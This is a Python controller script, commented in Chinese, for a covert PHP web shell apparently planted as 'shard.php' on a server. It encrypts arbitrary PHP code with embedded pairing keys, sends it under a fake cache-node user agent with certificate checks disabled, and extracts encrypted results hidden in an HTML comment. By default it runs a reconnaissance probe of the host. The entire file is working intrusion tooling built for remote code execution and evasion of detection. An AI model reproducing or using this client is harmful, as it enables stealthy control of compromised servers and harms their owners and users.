#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""shard-client —— 与 deploy/shard.php 配对的测试客户端（build.php 生成，含配对密钥）"""

import base64
import hashlib
import re
import ssl
import sys
import urllib.parse
import urllib.request
import zlib

S1_B64 = "UtJt/Sfj5P78YCKKAIXxnQ=="
NODE_A = "nd72c1745926284ad7"
SID_B = "a988d8bb9322d8a5"
POW_P2 = "3abc19d74347cf7921f8"

INFO_CODE = (
    "$o = [];"
    "$o[] = php_uname();"
    "$o[] = 'PHP ' . PHP_VERSION . ' (' . php_sapi_name() . ')';"
    "$o[] = 'cwd: ' . getcwd();"
    "$o[] = 'user: ' . get_current_user();"
    "echo implode(\"\\n\", $o);"
)

def inner_ks(key, n):
    out = b""
    i = 0
    while len(out) < n:
        out += hashlib.sha256(key + i.to_bytes(4, "big")).digest()
        i += 1
    return out[:n]

def xor(a, b):
    return bytes(x ^ y for x, y in zip(a, b))

def raw_deflate(data):
    c = zlib.compressobj(9, zlib.DEFLATED, -15)
    return c.compress(data) + c.flush()

def raw_inflate(data):
    return zlib.decompressobj(-15).decompress(data)

def solve_pow():
    p = POW_P2.encode()
    n = 0
    while True:
        if hashlib.sha256(p + str(n).encode()).digest()[:2] == b"\x00\x00":
            return str(n)
        n += 1

def send(url, code):
    s1 = base64.b64decode(S1_B64)
    k0 = hashlib.sha256(s1 + NODE_A.encode() + SID_B.encode()).digest()

    payload = raw_deflate(code.encode("utf-8", "replace"))
    ct = base64.b64encode(xor(payload, inner_ks(k0, len(payload)))).decode()

    sep = "&" if "?" in url else "?"
    req = urllib.request.Request(
        url + sep + "__sid=" + SID_B,
        data=urllib.parse.urlencode({"nd": solve_pow(), "ct": ct}).encode(),
        headers={"X-Node-Id": NODE_A, "User-Agent": "DynCache-Node/2.3"},
        method="POST",
    )
    ctx = ssl._create_unverified_context()
    with urllib.request.urlopen(req, timeout=30, context=ctx) as r:
        html = r.read().decode("utf-8", "replace")

    m = re.search(r"<!-- shard-sync:(.*?) -->", html, re.S)
    if not m:
        return ("[!] 未取到同步包（服务端可能走了控制台视图/闸未过）\n"
                "--- 响应前 400 字 ---\n" + html[:400])
    blob = base64.b64decode(m.group(1))
    return raw_inflate(xor(blob, inner_ks(k0, len(blob)))).decode("utf-8", "replace")

def main():
    if len(sys.argv) < 2:
        print("用法: python client.py <shard.php URL> [PHP代码]\n缺省执行环境信息探测")
        sys.exit(1)
    print(send(sys.argv[1], sys.argv[2] if len(sys.argv) > 2 else INFO_CODE))

if __name__ == "__main__":
    main()